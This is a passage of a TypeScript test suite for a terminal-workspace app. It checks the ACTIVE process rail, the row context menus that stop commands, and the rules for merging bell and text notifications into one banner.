    click(summaries(root)[0]); // expand chappa-ai
    click(projectRows(root)[0]); // activate chappa-ai's server pane (term 1)
    expect(projectRows(root)[0].classList.contains("active")).toBe(true);

    click(summaries(root)[0]); // expand health (chappa-ai collapses)…
    click(summaries(root)[0]); // …and expand chappa-ai again: cards are REBUILT
    // The stack still fronts chappa-ai's server panel, so its rebuilt card must
    // carry the accent at build time (activate() ran before the rebuild).
    expect(projectRows(root)[0].classList.contains("active")).toBe(true);
    panelDispose(app);
    root.remove();
  });
});

// --- ACTIVE area ---------------------------------------------------

const activeSection = (root: HTMLElement): HTMLElement =>
  root.querySelector<HTMLElement>(".chappa-active-section")!;

const activeRows = (root: HTMLElement): HTMLElement[] => [
  ...root.querySelectorAll<HTMLElement>(".chappa-active-row"),
];

const activeNames = (root: HTMLElement): Array<string | undefined> =>
  activeRows(root).map((r) => r.querySelector(".chappa-rail-name")?.textContent ?? undefined);

const activeTags = (root: HTMLElement): Array<string | null> =>
  activeRows(root).map((r) => r.querySelector<HTMLElement>(".chappa-active-project")?.title ?? null);

describe("App ACTIVE area", () => {
  it("sits at the TOP of the rail, its header kept while empty, a row when a process runs", async () => {
    const { root, app } = await multiProject();
    // The section opens the workspace block: directly under its title.
    const rail = root.querySelector(".chappa-rail")!;
    const active = rail.querySelector<HTMLElement>(".chappa-active-section")!;
    expect(active.previousElementSibling?.classList.contains("chappa-workspace-header")).toBe(true);
    // Empty state: the header stays (it carries the dashboard button), no
    // rows. The mount shell is running but carries no badge — a plain live
    // shell is not an ACTIVE row.
    expect(activeSection(root).style.display).not.toBe("none");
    expect(activeSection(root).querySelector(".chappa-dashboard-open")).not.toBeNull();
    expect(activeRows(root).length).toBe(0);
    expect(activeSection(root).querySelector(".chappa-active-count")?.textContent).toBe("0");

    await app.openProject(1); // trusted → auto-starts `server` (term 1)
    await FLUSH();
    // House header: uppercase label + right count.
    expect(activeSection(root).querySelector(".chappa-active-label")?.textContent).toBe("ACTIVE");
    expect(activeSection(root).querySelector(".chappa-active-count")?.textContent).toBe("1");
    const rows = activeRows(root);
    expect(rows.length).toBe(1);
    // Row anatomy: status dot + name; ONE project open → no owning-project tag.
    expect(rows[0].querySelector(".chappa-status-dot")).not.toBeNull();
    expect(rows[0].querySelector(".chappa-rail-name")?.textContent).toBe("server");
    expect(rows[0].querySelector(".chappa-active-project")).toBeNull();

    // The process exits: the list empties under the header.
    const appAny = app as unknown as {
      applyProcessStatus: (p: ipc.ProjectProcessStatusEvent) => void;
    };
    appAny.applyProcessStatus({ project_id: 1, name: "server", status: "exited", exit_code: 0, term_id: 1 });
    expect(activeRows(root).length).toBe(0);
    expect(activeSection(root).querySelector(".chappa-active-count")?.textContent).toBe("0");
    panelDispose(app);
    root.remove();
  });

  it("counts a same-name process in two projects as two rows, tagged apart (keying)", async () => {
    const { root, app } = await multiProject();
    await app.openProject(1); // chappa-ai's `server` → term 1
    await FLUSH();
    await app.openProject(2); // health's `server` → term 2
    await FLUSH();
    // Two rows, both named `server` — the (project, name) key holds — with
    // the muted owning-project tag now that MORE THAN ONE project is open.
    // Stable order: open projects in open order.
    expect(activeSection(root).querySelector(".chappa-active-count")?.textContent).toBe("2");
    expect(activeNames(root)).toEqual(["server", "server"]);
    expect(activeTags(root)).toEqual(["chappa-ai", "health"]);

    // ChappaAi's exits: only ITS row leaves — the same-name key must not bleed
    // across projects — and the survivor keeps its own tag.
    const appAny = app as unknown as {
      applyProcessStatus: (p: ipc.ProjectProcessStatusEvent) => void;
    };
    appAny.applyProcessStatus({ project_id: 1, name: "server", status: "exited", exit_code: 0, term_id: 1 });
    expect(activeNames(root)).toEqual(["server"]);
    expect(activeTags(root)).toEqual(["health"]);
    panelDispose(app);
    root.remove();
  });

  it("a BACKGROUND project's running process rows show with the project tag", async () => {
    const { root, app } = await multiProject();
    await app.openProject(1); // chappa-ai `server` runs, then chappa-ai collapses…
    await FLUSH();
    await app.openProject(2); // …behind health
    await FLUSH();
    const chappaAiRow = activeRows(root)[0];
    expect(chappaAiRow.dataset.projectId).toBe("1");
    expect(chappaAiRow.querySelector<HTMLElement>(".chappa-active-project")?.title).toBe("chappa-ai");
    expect(chappaAiRow.querySelector(".chappa-status-dot")?.classList.contains("starting")).toBe(true);
    panelDispose(app);
    root.remove();
  });

  it("attention keeps the row in place (ring, marker, header count) and clears exactly when the badge clears (activate)", async () => {
    const { root, app } = await multiProject();
    await app.openProject(1); // chappa-ai `server` → term 1
    await FLUSH();
    await app.openProject(2); // health `server` → term 2, active
    await FLUSH();
    // Park activation on the workspace shell so BOTH process panels are
    // hidden and can badge.
    click(root.querySelector(".chappa-rail-list .chappa-rail-item")!);
    expect(activeTags(root)).toEqual(["chappa-ai", "health"]);

    const need = activeSection(root).querySelector<HTMLButtonElement>(".chappa-active-need")!;
    expect(need.hidden).toBe(true);

    // A bell on health's hidden `server` (term 2): its row takes the
    // attention ring + marker WHERE IT IS — a row moving would move whatever
    // is under the pointer — and the header counts it.
    const d = drive(app);
    d.windowFocused = true;
    d.applyBell(bellEvent(2));
    let rows = activeRows(root);
    expect(activeTags(root)).toEqual(["chappa-ai", "health"]);
    expect(rows[1].classList.contains("attention")).toBe(true);
    expect(rows[1].querySelector(".chappa-active-attention")).not.toBeNull();
    expect(rows[0].classList.contains("attention")).toBe(false);
    expect(rows[0].querySelector(".chappa-active-attention")).toBeNull();
    expect(need.hidden).toBe(false);
    expect(need.textContent).toBe("1 need you");

    // Clicking the attention row activates the terminal — which is what
    // clears the badge, and the attention flag READS that state (no
    // parallel store): the ring drops, the order never changed, and the
    // process CARD's own badge is gone too.
    click(rows[1]);
    expect(d.activeId).toBe(2);
    rows = activeRows(root);
    expect(activeTags(root)).toEqual(["chappa-ai", "health"]);
    expect(rows.some((r) => r.classList.contains("attention"))).toBe(false);
    expect(need.hidden).toBe(true);
    expect(
      projectRows(root)[0].querySelector<HTMLElement>(".chappa-process-bell")!.style.display,
    ).toBe("none");
    panelDispose(app);
    root.remove();
  });

  it("clicking a background project's row expands THAT project and activates its terminal", async () => {
    const { calls, root, app } = await multiProject();
    await app.openProject(1); // chappa-ai `server` → term 1
    await FLUSH();
    await app.openProject(2); // health expanded, its `server` (term 2) active
    await FLUSH();
    const chappaAiRow = activeRows(root)[0];
    expect(chappaAiRow.querySelector<HTMLElement>(".chappa-active-project")?.title).toBe("chappa-ai");
    click(chappaAiRow);
    // ChappaAi expanded — from cache, NO IPC re-open (open_project resets the
    // runtime Rust-side) — and chappa-ai's own `server` panel took the activation,
    // not health's same-name one.
    expect(root.querySelector(".chappa-project-switcher")?.textContent).toBe("chappa-ai");
    expect(calls.openProject).toEqual([1, 2]);
    expect(drive(app).activeId).toBe(1);
    expect(projectRows(root)[0].classList.contains("active")).toBe(true);
    panelDispose(app);
    root.remove();
  });

  it("a badged workspace shell appears as a row and leaves when activation clears it", async () => {
    const { root, app } = await multiProject();
    await app.openProject(1); // `server` panel active; the mount shell hides
    await FLUSH();
    const d = drive(app);
    d.windowFocused = true;
    d.applyBell(bellEvent(900)); // the hidden mount shell
    const rows = activeRows(root);
    expect(activeSection(root).querySelector(".chappa-active-count")?.textContent).toBe("2");
    // The badged shell is an attention row: after the command (terminals
    // follow commands; attention does not re-sort), ringed, and — having no
    // owning project — untagged.
    expect(activeNames(root)).toEqual(["server", "shell"]);
    expect(rows[1].classList.contains("attention")).toBe(true);
    expect(rows[1].querySelector(".chappa-active-project")).toBeNull();

    // Click → the shell activates; the badge clears, and a live shell
    // WITHOUT a badge is not an ACTIVE row — it leaves the section (the
    // rail row's own bell badge cleared with it: same store).
    click(rows[1]);
    expect(drive(app).activeId).toBe(900);
    expect(activeNames(root)).toEqual(["server"]);
    expect(root.querySelector(".chappa-rail-list .chappa-rail-bell")).toBeNull();
    panelDispose(app);
    root.remove();
  });

  it("a badged BOUND terminal rows up tagged; its click expands the owner and activates it", async () => {
    const { root, app } = await projectTerminals({
      projects: [
        { id: 1, name: "chappa-ai", path: "/p/chappa-ai", icon: null, notificationLevel: null },
        { id: 2, name: "health", path: "/p/health", icon: null, notificationLevel: null },
      ],
    });
    click(termAdd(root)); // bound terminal → term 701, in project 1
    await FLUSH();
    await app.openProject(2); // project 1 collapses; 701 stays alive…
    await FLUSH();
    // …but 701 is still the ACTIVE panel (nothing auto-started in project
    // 2): park activation on the workspace shell so it can badge at all.
    click(root.querySelector(".chappa-rail-list .chappa-rail-item")!);
    expect(activeRows(root).length).toBe(0); // alive but unbadged = not listed

    const d = drive(app);
    d.windowFocused = true;
    d.applyActivity({ event: "term://activity", term_id: 701, seq: 1 });
    d.applyBell(bellEvent(701));
    const rows = activeRows(root);
    expect(rows.length).toBe(1);
    expect(rows[0].dataset.kind).toBe("terminal");
    expect(rows[0].querySelector(".chappa-rail-name")?.textContent).toBe("shell");
    expect(rows[0].querySelector<HTMLElement>(".chappa-active-project")?.title).toBe("chappa-ai");
    expect(rows[0].classList.contains("attention")).toBe(true);
    // Activity renders its own dot alongside the attention marker.
    expect(rows[0].querySelector(".chappa-active-activity")).not.toBeNull();

    click(rows[0]);
    // The owning project expanded and the terminal took activation, which
    // cleared both badges — the row is gone and the TERMINALS subsection
    // row shows clean.
    expect(root.querySelector(".chappa-project-switcher")?.textContent).toBe("chappa-ai");
    expect(drive(app).activeId).toBe(701);
    expect(activeRows(root).length).toBe(0);
    expect(termRows(root)[0].querySelector(".chappa-rail-bell")).toBeNull();
    panelDispose(app);
    root.remove();
  });

  it("skips rebuilding when nothing visible changed (the activeSig guard)", async () => {
    const { root, app } = await multiProject();
    await app.openProject(1);
    await FLUSH();
    const row = activeRows(root)[0];
    // A rail repaint with nothing visibly different keeps the SAME row node.
    (app as unknown as { renderRail: () => void }).renderRail();
    expect(activeRows(root)[0]).toBe(row);
    // A visible change (badge on the hidden mount shell) rebuilds.
    const d = drive(app);
    d.windowFocused = true;
    d.applyBell(bellEvent(900));
    expect(activeRows(root)[0]).not.toBe(row);
    panelDispose(app);
    root.remove();
  });

  it("closing a background project drops its rows from ACTIVE immediately", async () => {
    const { root, app } = await multiProject({
      confirmProjectClose: async () => true,
    });
    await app.openProject(1); // chappa-ai `server` runs
    await FLUSH();
    await app.openProject(2); // health `server` runs, expanded
    await FLUSH();
    expect(activeTags(root)).toEqual(["chappa-ai", "health"]);
    await app.closeProjectFlow(1); // background close: no renderRail path
    await FLUSH();
    expect(activeNames(root)).toEqual(["server"]);
    // Only ONE project is open again, so the owning-project tag hides.
    expect(activeTags(root)).toEqual([null]);
    panelDispose(app);
    root.remove();
  });
});

// --- ACTIVE: names, a set space, and notices on prompts ---------------

type ActiveDriver = NotifyDriver & {
  entries: Map<number, RailEntry>;
  applyTitle: (p: ipc.TerminalEventDto) => void;
  applyProcessStatus: (p: ipc.ProjectProcessStatusEvent) => void;
  applyWorkspaceStatus: (p: ipc.WorkspaceStatusEvent) => void;
  collectActiveRows: () => ActiveRow[];
  onSettingsChanged: (s: Settings) => void;
  wsCmds: Map<string, { notify?: ipc.ActivityNotice | null }>;
};
const act = (app: App): ActiveDriver => app as unknown as ActiveDriver;

/** A workspace with two commands: `feed` auto-starts as terminal 42, `idle`
 *  stays stopped. */
async function activeWorkspace(
  settings?: AppOptions["settings"],
): Promise<{ api: TerminalApi; root: HTMLElement; app: App }> {
  const { api } = stubApi();
  vi.mocked(api.listWorkspaceCommands).mockResolvedValue([
    wsCmdDto("feed", "node feed.mjs", { autoStart: true }),
    wsCmdDto("idle", "node idle.mjs"),
  ]);
  vi.mocked(api.startWorkspaceCommand).mockImplementation(async (name: string) => (name === "feed" ? 42 : 43));
  const root = document.createElement("div");
  document.body.appendChild(root);
  const app = new App({ root, api, confirm: async () => false, ...(settings ? { settings } : {}) });
  await app.mount();
  await FLUSH();
  act(app).applyWorkspaceStatus({ name: "feed", status: "running", exit_code: null, term_id: 42 });
  await app.newShell(); // a plain shell takes the screen, so 42 is hidden
  await FLUSH();
  return { api, root, app };
}

const settingsWith = (over: Partial<Settings>): Settings => ({ ...stubSettings().store.get(), ...over });

describe("App ACTIVE names, room and notices", () => {
  it("names a running workspace command by its command, never by its console title, and a badge never makes a second row", async () => {
    const { root, app } = await activeWorkspace();
    const d = act(app);
    // The console reports the program's path as the title.
    d.applyTitle({ event: "term://title", term_id: 42, seq: 1, title: "C:\\tools\\node\\node.exe" });
    expect(activeNames(root)).toEqual(["feed"]);
    expect(activeRows(root)[0].dataset.kind).toBe("process");
    expect(activeRows(root)[0].dataset.key).toBe("ws:feed");
    // A bell on the hidden command: the same row carries it.
    d.windowFocused = true;
    d.applyBell(bellEvent(42));
    expect(activeNames(root)).toEqual(["feed"]);
    expect(activeRows(root)[0].classList.contains("attention")).toBe(true);
    // Its click fronts the command's pane.
    click(activeRows(root)[0]);
    expect(d.activeId).toBe(42);
    // Stopped, it leaves; the stopped command never had a row.
    d.applyWorkspaceStatus({ name: "feed", status: "stopped", exit_code: 0, term_id: null });
    expect(activeNames(root)).toEqual([]);
    panelDispose(app);
    root.remove();
  });

  it("a terminal whose title is only a program path is named by the terminal", async () => {
    const { root, app } = await multiProject();
    const d = act(app);
    await app.openProject(1); // `server` takes the screen; the mount shell (900) hides
    await FLUSH();
    d.applyTitle({ event: "term://title", term_id: 900, seq: 1, title: "C:\\Program Files\\PowerShell\\7\\pwsh.exe" });
    d.windowFocused = true;
    d.applyBell(bellEvent(900));
    expect(activeNames(root)).toEqual(["server", "shell"]);
    // A real title is kept.
    d.applyTitle({ event: "term://title", term_id: 900, seq: 2, title: "vim notes.md" });
    expect(activeNames(root)).toEqual(["server", "vim notes.md"]);
    panelDispose(app);
    root.remove();
  });

  it("tells a bare program path from a title that names something", () => {
    for (const path of ["C:\\Users\\someone\\.cargo\\bin\\tool.exe", "C:/tools/x.exe", "\\\\server\\share\\run.cmd", "/usr/bin/node"]) {
      expect(isProgramPathTitle(path), path).toBe(true);
    }
    for (const title of ["vim notes.md", "C:\\work - vim", "npm run dev", "~/src", "user@host: ~/x", ""]) {
      expect(isProgramPathTitle(title), title).toBe(false);
    }
  });

  it("keeps a set space: the list is N rows tall whatever runs, and the section under it stays put", async () => {
    const { root, app } = await multiProject();
    const list = activeSection(root).querySelector<HTMLElement>(".chappa-active-list")!;
    const below = activeSection(root).nextElementSibling;
    const room = (): string => list.style.getPropertyValue("--chappa-active-rows");
    // The stylesheet sizes the list from the row count, not from its rows,
    // and scrolls inside it.
    const css = [...document.querySelectorAll("style")].map((s) => s.textContent ?? "").join("\n");
    expect(css).toMatch(/\.chappa-active-list\{[^}]*height:calc\(var\(--chappa-active-rows, 5\) \* var\(--chappa-active-row-h\)\)/);
    expect(css).toMatch(/\.chappa-active-list\{[^}]*overflow-y:auto/);
    expect(css).toMatch(/\.chappa-active-row\{[^}]*height:var\(--chappa-active-row-h\)/);
    expect(room()).toBe("5");
    const style0 = list.getAttribute("style");

    await app.openProject(1);
    await FLUSH();
    await app.openProject(2);
    await FLUSH();
    const d = act(app);
    d.windowFocused = true;
    click(root.querySelector(".chappa-rail-list .chappa-rail-item")!);
    d.applyBell(bellEvent(1));
    expect(activeRows(root).length).toBe(2);
    expect(list.getAttribute("style")).toBe(style0);
    expect(activeSection(root).nextElementSibling).toBe(below);

    d.applyProcessStatus({ project_id: 1, name: "server", status: "exited", exit_code: 0, term_id: 1 });
    d.applyProcessStatus({ project_id: 2, name: "server", status: "exited", exit_code: 0, term_id: 2 });
    expect(activeRows(root).length).toBe(0);
    expect(list.getAttribute("style")).toBe(style0);
    expect(activeSection(root).nextElementSibling).toBe(below);

    // The row count is a setting.
    d.onSettingsChanged(settingsWith({ activeRows: 8 }));
    expect(room()).toBe("8");
    panelDispose(app);
    root.remove();
  });

  it("the header's need-you count brings the first waiting row into view and fronts it", async () => {
    const { root, app } = await multiProject();
    await app.openProject(1);
    await FLUSH();
    await app.openProject(2);
    await FLUSH();
    const d = act(app);
    d.windowFocused = true;
    click(root.querySelector(".chappa-rail-list .chappa-rail-item")!);
    d.applyBell(bellEvent(2));
    const need = activeSection(root).querySelector<HTMLButtonElement>(".chappa-active-need")!;
    expect(need.textContent).toBe("1 need you");
    const scrolled: string[] = [];
    const proto = HTMLElement.prototype as unknown as { scrollIntoView?: unknown };
    const before = proto.scrollIntoView;
    proto.scrollIntoView = function (this: HTMLElement) {
      scrolled.push(this.dataset.key ?? "");
    };
    try {
      click(need);
    } finally {
      proto.scrollIntoView = before;
    }
    expect(scrolled).toEqual(["cmd:2:server"]);
    expect(d.activeId).toBe(2);
    // Pressing it did not fold the section away.
    expect(activeSection(root).querySelector<HTMLElement>(".chappa-active-list")!.hidden).toBe(false);
    expect(need.hidden).toBe(true);
    panelDispose(app);
    root.remove();
  });

  it("a command notices prompts by default: output marks nothing, a bell or notification does, and so does an exit with an error", async () => {
    const { root, app } = await multiProject();
    await app.openProject(1);
    await FLUSH();
    const d = act(app);
    d.windowFocused = true;
    click(root.querySelector(".chappa-rail-list .chappa-rail-item")!); // `server` (1) hides
    const card = projectRows(root)[0];
    const dot = card.querySelector<HTMLElement>(".chappa-process-activity")!;
    const bell = card.querySelector<HTMLElement>(".chappa-process-bell")!;

    d.applyActivity({ event: "term://activity", term_id: 1, seq: 1 });
    expect(dot.style.display).toBe("none");
    expect(d.collectActiveRows()[0]).toMatchObject({ name: "server", activity: false, attention: null });

    d.applyNotify(notifyEvent(1, "build", "needs a password"));
    expect(bell.style.display).toBe("inline");
    expect(d.collectActiveRows()[0].attention).toBe("badge");

    // A clean exit is not news; an exit with an error is.
    d.applyProcessStatus({ project_id: 1, name: "server", status: "exited", exit_code: 0, term_id: 1 });
    expect(dot.style.display).toBe("none");
    d.applyProcessStatus({ project_id: 1, name: "server", status: "exited", exit_code: 2, term_id: 1 });
    expect(dot.style.display).toBe("inline-block");
    panelDispose(app);
    root.remove();
  });

  it("an exit with an error on screen marks nothing, and only failed or non-zero exits count", async () => {
    expect(isErrorExit("failed", null)).toBe(true);
    expect(isErrorExit("exited", 1)).toBe(true);
    expect(isErrorExit("exited", 0)).toBe(false);
    expect(isErrorExit("exited", null)).toBe(false);
    expect(isErrorExit("stopped", 1)).toBe(false);
    const { root, app } = await multiProject();
    await app.openProject(1); // `server` (1) is the pane on screen
    await FLUSH();
    const d = act(app);
    expect(d.activeId).toBe(1);
    d.applyProcessStatus({ project_id: 1, name: "server", status: "failed", exit_code: 1, term_id: 1 });
    expect(projectRows(root)[0].querySelector<HTMLElement>(".chappa-process-activity")!.style.display).toBe("none");
    panelDispose(app);
    root.remove();
  });

  it("notify: output, or the setting for all commands, lights hidden output again", async () => {
    // The command's own notify.
    {
      const { root, app } = await multiProject({
        processes: COLLIDING_PROCESSES.map((p) => (p.name === "server" ? { ...p, notify: "output" as const } : p)),
      });
      await app.openProject(1);
      await FLUSH();
      const d = act(app);
      click(root.querySelector(".chappa-rail-list .chappa-rail-item")!);
      d.applyActivity({ event: "term://activity", term_id: 1, seq: 1 });
      expect(projectRows(root)[0].querySelector<HTMLElement>(".chappa-process-activity")!.style.display).toBe("inline-block");
      expect(d.collectActiveRows()[0].activity).toBe(true);
      panelDispose(app);
      root.remove();
    }
    // The setting, for a command without its own.
    {
      const settings = stubSettings({ commandActivityNotice: "output" });
      await settings.store.load();
      const { root, app } = await multiProject({ settings: settings.store });
      await app.openProject(1);
      await FLUSH();
      const d = act(app);
      click(root.querySelector(".chappa-rail-list .chappa-rail-item")!);
      d.applyActivity({ event: "term://activity", term_id: 1, seq: 1 });
      expect(projectRows(root)[0].querySelector<HTMLElement>(".chappa-process-activity")!.style.display).toBe("inline-block");
      // ...and a command's own `prompts` wins over it.
      processRowByTerm(app, 1).notify = "prompts";
      click(projectRows(root)[0]);
      click(root.querySelector(".chappa-rail-list .chappa-rail-item")!);
      d.applyActivity({ event: "term://activity", term_id: 1, seq: 2 });
      expect(projectRows(root)[0].querySelector<HTMLElement>(".chappa-process-activity")!.style.display).toBe("none");
      panelDispose(app);
      root.remove();
    }
  });

  it("a workspace command follows its notify the same way", async () => {
    const { root, app } = await activeWorkspace();
    const d = act(app);
    d.applyActivity({ event: "term://activity", term_id: 42, seq: 1 });
    expect(d.collectActiveRows().find((r) => r.name === "feed")?.activity).toBe(false);
    d.wsCmds.get("feed")!.notify = "output";
    d.applyActivity({ event: "term://activity", term_id: 42, seq: 2 });
    expect(d.collectActiveRows().find((r) => r.name === "feed")?.activity).toBe(true);
    expect(activeRows(root).find((r) => r.dataset.key === "ws:feed")?.querySelector(".chappa-active-activity")).not.toBeNull();
    panelDispose(app);
    root.remove();
  });

  it("keys rows the dashboard's way", () => {
    expect(activeRowKey({ kind: "process", projectId: 3, processName: "web", termId: 7 })).toBe("cmd:3:web");
    expect(activeRowKey({ kind: "process", projectId: null, processName: "feed", termId: 7 })).toBe("ws:feed");
    expect(activeRowKey({ kind: "terminal", projectId: null, processName: null, termId: 7 })).toBe("term:7");
  });
});

// --- ACTIVE: the row's own context menu ------------------------------

describe("App ACTIVE context menu", () => {
  const rightClick = (el: Element): void => {
    el.dispatchEvent(new MouseEvent("contextmenu", { bubbles: true, cancelable: true, clientX: 5, clientY: 5 }));
  };
  const rowMenu = (root: HTMLElement): HTMLElement => root.querySelector<HTMLElement>(".chappa-row-menu")!;
  const wsMenu = (root: HTMLElement): HTMLElement => root.querySelector<HTMLElement>(".chappa-ws-cmd-menu")!;
  const wsLabels = (root: HTMLElement): string[] =>
    [...wsMenu(root).querySelectorAll(".chappa-row-menu-item")].map((b) => b.textContent ?? "");
  const activeByKey = (root: HTMLElement, key: string): HTMLElement =>
    activeRows(root).find((r) => r.dataset.key === key)!;
  type MenuDriver = {
    openProjects: Map<number, { processRows: Map<string, ProcessRow> }>;
    renderActiveSection: () => void;
  };

  it("a project command's row opens its command menu, and Stop stops THAT project's command", async () => {
    const { calls, root, app } = await multiProject();
    await app.openProject(1); // chappa-ai `server` → term 1
    await FLUSH();
    await app.openProject(2); // health `server` → term 2, health expanded
    await FLUSH();
    rightClick(projectRows(root)[0]); // health's own `server` card
    const home = menuLabels(root);
    expect(home[0]).toBe("Stop");
    rowMenu(root).style.display = "none";

    rightClick(activeByKey(root, "cmd:2:server"));
    expect(rowMenu(root).style.display).toBe("block");
    expect(menuLabels(root)).toEqual(home);
    rowMenu(root).style.display = "none";

    // The same-name command of the OTHER project: the menu acts on it.
    rightClick(activeByKey(root, "cmd:1:server"));
    rowMenu(root).querySelector<HTMLButtonElement>(':scope > [data-action="stop"]')!.click();
    await FLUSH();
    expect(calls.stopProcess).toEqual([[1, "server"]]);
    panelDispose(app);
    root.remove();
  });

  it("a project command's row whose command is gone opens nothing", async () => {
    const { root, app } = await multiProject();
    await app.openProject(1);
    await FLUSH();
    const row = activeByKey(root, "cmd:1:server");
    (app as unknown as MenuDriver).openProjects.get(1)!.processRows.delete("server");
    rightClick(row);
    expect(rowMenu(root).style.display).not.toBe("block");
    panelDispose(app);
    root.remove();
  });

  it("a workspace command's row opens the workspace command menu, and Stop stops it", async () => {
    const { api, root, app } = await activeWorkspace();
    rightClick(root.querySelector(".chappa-workspace-cmds .chappa-process-row")!); // `feed`'s card
    const home = wsLabels(root);
    wsMenu(root).style.display = "none";

    rightClick(activeByKey(root, "ws:feed"));
    expect(wsMenu(root).style.display).toBe("block");
    expect(wsLabels(root)).toEqual(home);
    wsMenu(root).querySelector<HTMLButtonElement>(".chappa-ws-cmd-stop")!.click();
    await FLUSH();
    expect(api.stopWorkspaceCommand).toHaveBeenCalledWith("feed");
    panelDispose(app);
    root.remove();
  });

  it("a workspace command's row whose command is gone opens nothing", async () => {
    const { root, app } = await activeWorkspace();
    const row = activeByKey(root, "ws:feed");
    act(app).wsCmds.delete("feed");
    rightClick(row);
    expect(wsMenu(root).style.display).not.toBe("block");
    panelDispose(app);
    root.remove();
  });

  it("a plain terminal's row opens no menu, as its own row has none", async () => {
    const { root, app } = await openedProject(); // the mount shell 900 is hidden
    const entry = act(app).entries.get(900)!;
    act(app).entries.set(900, railReducer({ ...entry, status: "running" }, { type: "bell" }));
    (app as unknown as MenuDriver).renderActiveSection();
    const row = activeByKey(root, "term:900");
    rightClick(row);
    for (const m of root.querySelectorAll<HTMLElement>(".chappa-row-menu")) {
      expect(m.style.display).not.toBe("block");
    }
    panelDispose(app);
    root.remove();
  });
});

// --- notification banners + center ---------------------------------

const centerOf = (app: App): NotifyCenter =>
  (app as unknown as { center: NotifyCenter }).center;

const banners = (root: HTMLElement): HTMLElement[] => [
  ...root.querySelectorAll<HTMLElement>(".chappa-banner"),
];

const bellBtn = (root: HTMLElement): HTMLButtonElement =>
  root.querySelector<HTMLButtonElement>(".chappa-notify-bell")!;

const bellCount = (root: HTMLElement): HTMLElement =>
  root.querySelector<HTMLElement>(".chappa-notify-bell-count")!;

const drawerEl = (root: HTMLElement): HTMLElement | null =>
  root.querySelector<HTMLElement>(".chappa-drawer");

const drawerRows = (root: HTMLElement): HTMLElement[] => [
  ...root.querySelectorAll<HTMLElement>(".chappa-drawer-row"),
];

describe("App notifications — a bell and a text sent together are one event", () => {
  /** Term 1 (the auto-started process) is active; the mount shell 900 and
   *  the started second command's terminal are hidden. */
  async function merging(level: ipc.ProjectInfoDto["notificationLevel"] = null) {
    const clock = testClock();
    const opened = await openedProject(
      { projects: [{ id: 1, name: "chappa-ai", path: "/p/chappa-ai", icon: null, notificationLevel: level }] },
      clock.now,
    );
    const d = drive(opened.app);
    d.windowFocused = false;
    return { ...opened, clock, d };
  }

  it("text right after a bell replaces the bell's entry: one entry, one toast, one unread", async () => {
    const { calls, root, app, clock, d } = await merging();
    d.applyBell(bellEvent(900));
    expect(calls.osNotify).toEqual([["shell", "Bell"]]);
    clock.advance(1500);
    d.applyNotify(notifyEvent(900, "cargo", "waiting for your input"));
    // All: the bell already toasted, so the text does not toast again.
    expect(calls.osNotify).toEqual([["shell", "Bell"]]);
    const entries = centerOf(app).entries;
    expect(entries.length).toBe(1);
    expect(entries[0]).toMatchObject({ kind: "notify", title: "cargo", body: "waiting for your input", read: false });
    expect(bellCount(root).textContent).toBe("1");
    expect(root.querySelectorAll(".chappa-rail-bell").length).toBe(1);
    panelDispose(app);
    root.remove();
  });

  it("a bell right after text adds nothing", async () => {
    const { calls, root, app, clock, d } = await merging();
    d.applyNotify(notifyEvent(900, "cargo", "done"));
    clock.advance(1999);
    d.applyBell(bellEvent(900));
    expect(calls.osNotify).toEqual([["cargo", "done"]]);
    expect(centerOf(app).entries.map((e) => e.title)).toEqual(["cargo"]);
    expect(bellCount(root).textContent).toBe("1");
    panelDispose(app);
    root.remove();
  });

  it("repeated bells collapse into the first; a lone bell still reads Bell", async () => {
    const { calls, root, app, clock, d } = await merging();
    d.applyBell(bellEvent(900));
    clock.advance(500);
    d.applyBell(bellEvent(900));
    clock.advance(500);
    d.applyBell(bellEvent(900));
    expect(calls.osNotify).toEqual([["shell", "Bell"]]);
    expect(centerOf(app).entries.map((e) => [e.kind, e.body])).toEqual([["bell", "Bell"]]);
    expect(bellCount(root).textContent).toBe("1");
    panelDispose(app);
    root.remove();
  });

  it("at the window's edge they are two events again", async () => {
    const { calls, root, app, clock, d } = await merging();
    d.applyBell(bellEvent(900));
    clock.advance(2000);
    d.applyNotify(notifyEvent(900, "cargo", "done"));
    expect(calls.osNotify).toEqual([
      ["shell", "Bell"],
      ["cargo", "done"],
    ]);
    expect(centerOf(app).entries.map((e) => e.kind)).toEqual(["notify", "bell"]);
    clock.advance(2000);
    d.applyBell(bellEvent(900));
    // A second event, but the same message as the first bell: that entry
    // counts it and comes back on top (one entry per source and message).
    expect(centerOf(app).entries.map((e) => [e.kind, e.count])).toEqual([
      ["bell", 2],
      ["notify", 1],
    ]);
    expect(calls.osNotify.length).toBe(3);
    expect(bellCount(root).textContent).toBe("2");
    panelDispose(app);
    root.remove();
  });

  it("different terminals never merge", async () => {
    const { calls, root, app, d } = await merging();
    const rows = projectRows(root);
    click(rowButton(rows[1], "Start")); // term 2 takes the view; term 1 hides
    await FLUSH();
    d.applyBell(bellEvent(900));
    d.applyNotify(notifyEvent(1, "cargo", "done"));
    d.applyBell(bellEvent(1));
    expect(calls.osNotify).toEqual([
      ["shell", "Bell"],
      ["cargo", "done"],
    ]);
    expect(centerOf(app).entries.map((e) => [e.termId, e.kind])).toEqual([
      [1, "notify"],
      [900, "bell"],
    ]);
    expect(bellCount(root).textContent).toBe("2");
    panelDispose(app);
    root.remove();
  });

  it("Important: the bell only badges, so the text that follows it is the one toast", async () => {
    const { calls, root, app, clock, d } = await merging("important");
    d.applyBell(bellEvent(900));
    expect(calls.osNotify).toEqual([]);
    clock.advance(800);
    d.applyNotify(notifyEvent(900, "cargo", "done"));
    expect(calls.osNotify).toEqual([["cargo", "done"]]);
    clock.advance(800);
    d.applyBell(bellEvent(900));
    expect(calls.osNotify).toEqual([["cargo", "done"]]);
    expect(centerOf(app).entries.map((e) => e.title)).toEqual(["cargo"]);
    expect(bellCount(root).textContent).toBe("1");
    panelDispose(app);
    root.remove();
  });

  it("None: no toast either way, still one silent entry", async () => {
    const { calls, root, app, clock, d } = await merging("none");
    d.applyBell(bellEvent(900));
    clock.advance(100);
    d.applyNotify(notifyEvent(900, "cargo", "done"));
    expect(calls.osNotify).toEqual([]);
    expect(centerOf(app).entries.map((e) => e.kind)).toEqual(["notify"]);
    expect(bellCount(root).textContent).toBe("1");
    expect(root.querySelector(".chappa-rail-bell")).not.toBeNull();
    panelDispose(app);
    root.remove();
  });

  it("focused window: the bell's banner turns into the text, no second banner", async () => {
    const { calls, root, app, clock, d } = await merging();
    d.windowFocused = true;
    d.applyBell(bellEvent(900));
    expect(banners(root).length).toBe(1);
    clock.advance(300);
    d.applyNotify(notifyEvent(900, "cargo", "done"));
    const cards = banners(root);
